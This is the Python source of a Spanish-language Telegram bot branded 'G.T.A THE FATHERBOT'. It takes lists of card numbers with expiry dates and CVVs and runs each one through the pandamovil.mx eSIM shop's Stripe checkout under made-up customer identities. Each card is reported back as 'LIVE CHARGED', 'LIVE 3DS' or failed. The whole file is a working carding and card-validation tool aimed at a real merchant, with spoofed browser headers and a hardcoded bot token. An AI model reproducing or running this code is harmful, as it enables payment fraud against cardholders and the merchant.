import logging
import os
import random
import re
import string
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests
import telebot

BOT_TOKEN = os.getenv(
    "BOT_TOKEN", "8683769348:AAHfqc_ZRJj_tfALTGt3uMBDoiZeuoYK-OY"
).strip()

BASE_URL = "https://pandamovil.mx/api-proxy"
STRIPE_API_BASE = "https://api.stripe.com/v1"
STRIPE_PK_DEFAULT = os.getenv("STRIPE_PK", "").strip()
MAX_WORKERS = 1
MAX_INTENTOS_POR_TARJETA = 1

logging.basicConfig(
    level=logging.INFO, format="%(asctime)s - %(levelname)s - %(message)s"
)
logger = logging.getLogger(__name__)

BIN_PREFIXES = {
    "557910": "BANCO SANTANDER MEXICO DEBIT 🇲🇽",
    "520416": "BANCO SANTANDER MEXICO 🇲🇽",
    "415231": "BBVA MEXICO DEBIT 🇲🇽",
    "491566": "BBVA MEXICO CREDIT 🇲🇽",
    "526794": "BANORTE MEXICO 🇲🇽",
    "476696": "BANORTE MEXICO 🇲🇽",
    "549113": "CITIBANAMEX MEXICO 🇲🇽",
    "402762": "CITIBANAMEX MEXICO 🇲🇽",
    "518534": "SCOTIABANK MEXICO 🇲🇽",
    "449854": "HSBC MEXICO 🇲🇽",
    "521052": "NU MEXICO CREDIT 🇲🇽",
    "530691": "NU MEXICO CREDIT 🇲🇽",
    "557907": "SPIN BY OXXO DEBIT 🇲🇽",
}


def detectar_banco_por_bin(tarjeta_raw):
    digitos = re.sub(r"\D", "", str(tarjeta_raw or ""))
    if len(digitos) < 6:
        return "BANCO NO IDENTIFICADO 🇲🇽"
    for longitud in (8, 6):
        prefijo = digitos[:longitud]
        if prefijo in BIN_PREFIXES:
            return BIN_PREFIXES[prefijo]
    if digitos.startswith("4"):
        return "VISA CARD 🇲🇽"
    if digitos[:2] in ("51", "52", "53", "54", "55") or (
        len(digitos) >= 4 and 2221 <= int(digitos[:4]) <= 2720
    ):
        return "MASTERCARD 🇲🇽"
    if digitos.startswith(("34", "37")):
        return "AMERICAN EXPRESS 🇲🇽"
    return "BANCO NO IDENTIFICADO 🇲🇽"


class PandamovilRunner:
    def __init__(self, base_url=BASE_URL, stripe_pk=STRIPE_PK_DEFAULT, timeout=25):
        self.base_url = base_url.rstrip("/")
        self.stripe_pk = stripe_pk
        self.timeout = timeout

    def _panda_headers(self):
        return {
            "Content-Type": "application/json",
            "Accept": "application/json, text/plain, */*",
            "Origin": "https://pandamovil.mx",
            "Referer": "https://pandamovil.mx/tienda/?service=movil&porta=1",
            "User-Agent": (
                "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                "(KHTML, like Gecko) Chrome/154.0.0.0 Mobile Safari/537.36"
            ),
        }

    def _gen_cliente(self):
        sufijo = "".join(
            random.choice(string.ascii_lowercase + string.digits)
            for _ in range(7)
        )
        return {
            "name": f"Raul Gallardo {random.randint(100, 999)}",
            "email": f"braulo_{sufijo}@gmail.com",
            "phone": f"81{random.randint(10000000, 99999999)}",
        }

    def obtener_pk_stripe(self, session):
        if self.stripe_pk:
            return self.stripe_pk
        r = session.get(
            f"{self.base_url}/api/public/ecommerce/gateways",
            params={"company_id": 1},
            headers=self._panda_headers(),
            timeout=self.timeout,
        )
        r.raise_for_status()
        data = r.json()
        gateways = data.get("gateways") if isinstance(data, dict) else data
        if isinstance(gateways, list):
            for gw in gateways:
                if str(gw.get("key", "")).lower() == "stripe":
                    for k in ("publishable_key", "public_key", "pk", "key_public"):
                        if gw.get(k):
                            self.stripe_pk = gw[k]
                            return self.stripe_pk
                    creds = gw.get("credentials") or gw.get("config") or {}
                    if isinstance(creds, dict):
                        for k in ("publishable_key", "public_key", "pk"):
                            if creds.get(k):
                                self.stripe_pk = creds[k]
                                return self.stripe_pk
        return ""

    def crear_payment_method_stripe(self, pk, carta, mes, ano, cvv, cliente):
        num_limpio = re.sub(r"\D", "", str(carta or ""))
        exp_month = str(int(str(mes or "1").strip()))
        ano_str = re.sub(r"\D", "", str(ano or ""))
        exp_year = f"20{ano_str[-2:]}" if len(ano_str) == 2 else ano_str[:4]
        cvc_limpio = str(cvv or "").strip()

        form_data = {
            "type": "card",
            "card[number]": num_limpio,
            "card[exp_month]": exp_month,
            "card[exp_year]": exp_year,
            "card[cvc]": cvc_limpio,
            "billing_details[name]": cliente["name"],
            "billing_details[email]": cliente["email"],
            "billing_details[phone]": cliente["phone"],
            "key": pk,
        }
        headers = {
            "Content-Type": "application/x-www-form-urlencoded",
            "Accept": "application/json",
            "Origin": "https://js.stripe.com",
            "Referer": "https://js.stripe.com/",
            "User-Agent": (
                "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                "(KHTML, like Gecko) Chrome/154.0.0.0 Mobile Safari/537.36"
            ),
        }
        r = requests.post(
            f"{STRIPE_API_BASE}/payment_methods",
            data=form_data,
            headers=headers,
            timeout=self.timeout,
        )
        return r.status_code, r.json() if r.content else {}

    def confirmar_payment_intent_stripe(self, pi_id, client_secret, pm_id, pk):
        form_data = {
            "payment_method": pm_id,
            "client_secret": client_secret,
            "return_url": "https://pandamovil.mx/tienda/?service=movil&porta=1",
            "key": pk,
        }
        headers = {
            "Content-Type": "application/x-www-form-urlencoded",
            "Accept": "application/json",
            "Origin": "https://js.stripe.com",
            "Referer": "https://js.stripe.com/",
            "User-Agent": (
                "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                "(KHTML, like Gecko) Chrome/154.0.0.0 Mobile Safari/537.36"
            ),
        }
        r = requests.post(
            f"{STRIPE_API_BASE}/payment_intents/{pi_id}/confirm",
            data=form_data,
            headers=headers,
            timeout=self.timeout,
        )
        return r.status_code, r.json() if r.content else {}

    def notificar_orden_pandamovil(self, session, order_uuid, pi_id, pm_id, pi_status):
        payload = {
            "order_uuid": order_uuid,
            "payment_intent_id": pi_id,
            "payment_method_id": pm_id,
            "status": pi_status,
        }
        for ruta in (
            "/api/ecommerce/stripe/confirm",
            f"/api/public/ecommerce/orders/{order_uuid}/confirm",
        ):
            try:
                resp = session.post(
                    f"{self.base_url}{ruta}",
                    json=payload,
                    headers=self._panda_headers(),
                    timeout=self.timeout,
                )
                if resp.status_code in (200, 201):
                    return resp.json() if resp.content else {"ok": True}
            except Exception:
                pass
        return None

    def procesar_tarjeta(
        self, carta, mes, ano, cvv, offer_id=86, quantity=1, sim_type="esim", modo="charge"
    ):
        banco = detectar_banco_por_bin(carta)
        ini = time.time()
        session = requests.Session()
        total_estimado = 149 * quantity

        try:
            cliente = self._gen_cliente()

            order_payload = {
                "company_id": 1,
                "source": "tienda-web",
                "payment_method": "stripe",
                "customer_name": cliente["name"],
                "customer_email": cliente["email"],
                "customer_phone": cliente["phone"],
                "customer": cliente,
                "items": [
                    {
                        "offer_id": offer_id,
                        "quantity": quantity,
                        "sim_type": sim_type,
                        "include_device": False,
                    }
                ],
            }
            r_order = session.post(
                f"{self.base_url}/api/public/ecommerce/orders",
                json=order_payload,
                headers=self._panda_headers(),
                timeout=self.timeout,
            )
            order_data = r_order.json() if r_order.content else {}

            if r_order.status_code not in (200, 201) or not isinstance(order_data, dict):
                return {
                    "estado_oper": "failed",
                    "mensaje_servicio": f"HTTP {r_order.status_code} en /orders: {str(order_data)[:140]}",
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": total_estimado,
                    "modo": modo,
                    "banco": banco,
                    "intentos_usados": MAX_INTENTOS_POR_TARJETA,
                }

            order_id = order_data.get("order_id")
            order_uuid = order_data.get("order_uuid")
            total = order_data.get("total") or total_estimado

            if not order_uuid:
                return {
                    "estado_oper": "failed",
                    "mensaje_servicio": f"Orden {order_id} sin order_uuid.",
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": total,
                    "modo": modo,
                    "banco": banco,
                    "intentos_usados": MAX_INTENTOS_POR_TARJETA,
                }

            r_init = session.post(
                f"{self.base_url}/api/ecommerce/stripe/init",
                json={"order_uuid": order_uuid},
                headers=self._panda_headers(),
                timeout=self.timeout,
            )
            init_data = r_init.json() if r_init.content else {}
            if r_init.status_code not in (200, 201) or not isinstance(init_data, dict):
                return {
                    "estado_oper": "failed",
                    "mensaje_servicio": f"HTTP {r_init.status_code} en /stripe/init: {str(init_data)[:140]}",
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": total,
                    "modo": modo,
                    "banco": banco,
                    "intentos_usados": MAX_INTENTOS_POR_TARJETA,
                }

            client_secret = (
                init_data.get("client_secret")
                or init_data.get("clientSecret")
                or (init_data.get("data") or {}).get("client_secret")
            )
            pk = (
                init_data.get("publishable_key")
                or init_data.get("public_key")
                or self.obtener_pk_stripe(session)
            )

            if not client_secret or "_secret_" not in client_secret:
                return {
                    "estado_oper": "failed",
                    "mensaje_servicio": f"Sin client_secret en /stripe/init: {str(init_data)[:110]}",
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": total,
                    "modo": modo,
                    "banco": banco,
                    "intentos_usados": MAX_INTENTOS_POR_TARJETA,
                }

            if not pk:
                return {
                    "estado_oper": "auth_live",
                    "mensaje_servicio": f"Order #{order_id} init OK (falta pk_live para confirmar en Stripe).",
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": total,
                    "modo": modo,
                    "banco": banco,
                    "intentos_usados": MAX_INTENTOS_POR_TARJETA,
                }

            pi_id = client_secret.split("_secret_")[0]

            st_pm, pm_data = self.crear_payment_method_stripe(
                pk, carta, mes, ano, cvv, cliente
            )
            if st_pm != 200 or not pm_data.get("id"):
                err_msg = (
                    (pm_data.get("error") or {}).get("message")
                    or str(pm_data)[:120]
                )
                return {
                    "estado_oper": "failed",
                    "mensaje_servicio": f"PM error: {err_msg}",
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": total,
                    "modo": modo,
                    "banco": banco,
                    "intentos_usados": MAX_INTENTOS_POR_TARJETA,
                }

            pm_id = pm_data["id"]

            st_cf, cf_data = self.confirmar_payment_intent_stripe(
                pi_id, client_secret, pm_id, pk
            )
            pi_status = cf_data.get("status") or ""
            err_obj = cf_data.get("error") or {}

            if st_cf == 200 and pi_status == "succeeded":
                self.notificar_orden_pandamovil(
                    session, order_uuid, pi_id, pm_id, pi_status
                )
                estado_final = "charged_live"
                msg_final = f"Orden #{order_id} pagada (PI {pi_id} · succeeded)."
            elif st_cf == 200 and pi_status in (
                "requires_action",
                "processing",
                "requires_capture",
            ):
                estado_final = "auth_live"
                msg_final = f"PI {pi_id} estado={pi_status} (3DS/acción requerida)."
            else:
                estado_final = "failed"
                msg_final = (
                    err_obj.get("message")
                    or err_obj.get("decline_code")
                    or f"Estado={pi_status or st_cf}"
                )

            return {
                "estado_oper": estado_final,
                "mensaje_servicio": str(msg_final)[:150],
                "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                "monto": total,
                "modo": modo,
                "banco": banco,
                "intentos_usados": MAX_INTENTOS_POR_TARJETA,
            }

        except Exception as ex:
            logger.exception("Error en intento HTTP Pandamóvil")
            return {
                "estado_oper": "failed",
                "mensaje_servicio": str(ex)[:150],
                "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                "monto": total_estimado,
                "modo": modo,
                "banco": banco,
                "intentos_usados": MAX_INTENTOS_POR_TARJETA,
            }
        finally:
            session.close()

    def proc_arch(self, txt_cuerpo_raw, offer_id=86, quantity=1, sim_type="esim", modo="charge"):
        respuestas = []
        lineas = [
            l.strip() for l in (txt_cuerpo_raw or "").splitlines() if l.strip()
        ]
        with ThreadPoolExecutor(max_workers=MAX_WORKERS) as pool:
            futuros = {}
            for linea in lineas:
                partes = linea.split("|") if "|" in linea else linea.split(",")
                if len(partes) < 4:
                    continue
                num, mes, ano, cvc = [p.strip() for p in partes[:4]]
                fut = pool.submit(
                    self.procesar_tarjeta,
                    num,
                    mes,
                    ano,
                    cvc,
                    offer_id,
                    quantity,
                    sim_type,
                    modo,
                )
                futuros[fut] = linea
            for fut in as_completed(futuros):
                res = fut.result()
                res["origLine"] = futuros[fut]
                respuestas.append(res)
        return respuestas


user_selected_action = {}
runner = PandamovilRunner(base_url=BASE_URL, stripe_pk=STRIPE_PK_DEFAULT)
app_telebot = telebot.TeleBot(BOT_TOKEN)


def construir_salida_grafica(detalles, etiqueta_origen):
    modo = detalles.get("modo", "charge")
    estado = detalles.get("estado_oper", "failed")
    emoji = (
        "🟢"
        if estado == "charged_live"
        else ("🟡" if estado == "auth_live" else "🔴")
    )
    status_text = (
        "LIVE CHARGED"
        if estado == "charged_live"
        else (
            "LIVE 3DS / ACTION"
            if estado == "auth_live"
            else ("AUTH FAILED" if modo == "auth" else "CHARGED FAILED")
        )
    )
    importe_txt = f"${detalles.get('monto', 149)} MXN"
    banco = detalles.get("banco") or detectar_banco_por_bin(etiqueta_origen)
    msg = str(detalles.get("mensaje_servicio", "")).replace('"', "")
    tiempo = detalles.get("tiempo_real_duran", "00.00")

    return f"""{emoji} TRANSACCIÓN · {status_text}
━━━━━━━━━━━━━━━━━━━━━━

💳 Tarjeta: {etiqueta_origen}
💰 Importe: {importe_txt}
🏦 Banco: {banco}
🌐 Gateway: PANDAMOVIL (eSIM · 1 intento)
⏰ Tiempo: {tiempo} s
📡 Estado: {estado.upper()}
📇 Respuesta: {msg}

━━━━━━━━━━━━━━━━━━━━━━
   🗯 G.T.A THE FATHERBOT 🗯"""


@app_telebot.message_handler(commands=["start"])
def saludar_inicio(message):
    markup = telebot.types.ReplyKeyboardMarkup(
        resize_keyboard=True, row_width=2
    )
    markup.add(
        telebot.types.KeyboardButton("📱 Full 30d x1 ($149)"),
        telebot.types.KeyboardButton("📱 Full 30d x2 ($298)"),
        telebot.types.KeyboardButton("⚡ Xpress x1 ($79)"),
        telebot.types.KeyboardButton("🗓 Anual x1 ($1499)"),
    )
    app_telebot.reply_to(
        message,
        "Pandamóvil eSIM Runner (1 intento por tarjeta) — Selecciona una opción:",
        reply_markup=markup,
    )


@app_telebot.message_handler(
    func=lambda m: m.text
    in [
        "📱 Full 30d x1 ($149)",
        "📱 Full 30d x2 ($298)",
        "⚡ Xpress x1 ($79)",
        "🗓 Anual x1 ($1499)",
    ]
)
def manejar_botones(message):
    mapa = {
        "📱 Full 30d x1 ($149)": ("charge", 86, 1),
        "📱 Full 30d x2 ($298)": ("charge", 86, 2),
        "⚡ Xpress x1 ($79)": ("charge", 84, 1),
        "🗓 Anual x1 ($1499)": ("charge", 90, 1),
    }
    modo, offer_id, qty = mapa[message.text]
    user_selected_action[message.chat.id] = (modo, offer_id, qty)
    app_telebot.send_message(
        message.chat.id,
        f"Mándame el archivo .txt o texto con tarjetas para comprar eSIM (offer_id={offer_id}, x{qty}, 1 intento por tarjeta).",
    )


def ejecutar_lote(message, contenido, modo, offer_id, qty):
    lineas = [l for l in (contenido or "").splitlines() if l.strip()]
    app_telebot.send_message(
        message.chat.id,
        f"Procesando {len(lineas)} tarjetas (eSIM · 1 intento por tarjeta)... ⚡",
    )
    resultados = runner.proc_arch(
        contenido, offer_id=offer_id, quantity=qty, sim_type="esim", modo=modo
    )
    for res in resultados:
        app_telebot.send_message(
            message.chat.id,
            construir_salida_grafica(res, res.get("origLine", "")),
        )


@app_telebot.message_handler(func=lambda m: m.document is not None)
def manejar_doc(message):
    info = app_telebot.get_file(message.document.file_id)
    data = app_telebot.download_file(info.file_path)
    contenido = data.decode("utf-8", errors="ignore")
    modo, offer_id, qty = user_selected_action.pop(
        message.chat.id, ("charge", 86, 1)
    )
    ejecutar_lote(message, contenido, modo, offer_id, qty)


@app_telebot.message_handler(func=lambda m: bool(m.text))
def manejar_texto(message):
    if message.chat.id not in user_selected_action:
        return
    modo, offer_id, qty = user_selected_action.pop(message.chat.id)
    ejecutar_lote(message, message.text, modo, offer_id, qty)


if __name__ == "__main__":
    app_telebot.remove_webhook()
    app_telebot.polling(none_stop=True, interval=0, timeout=20)
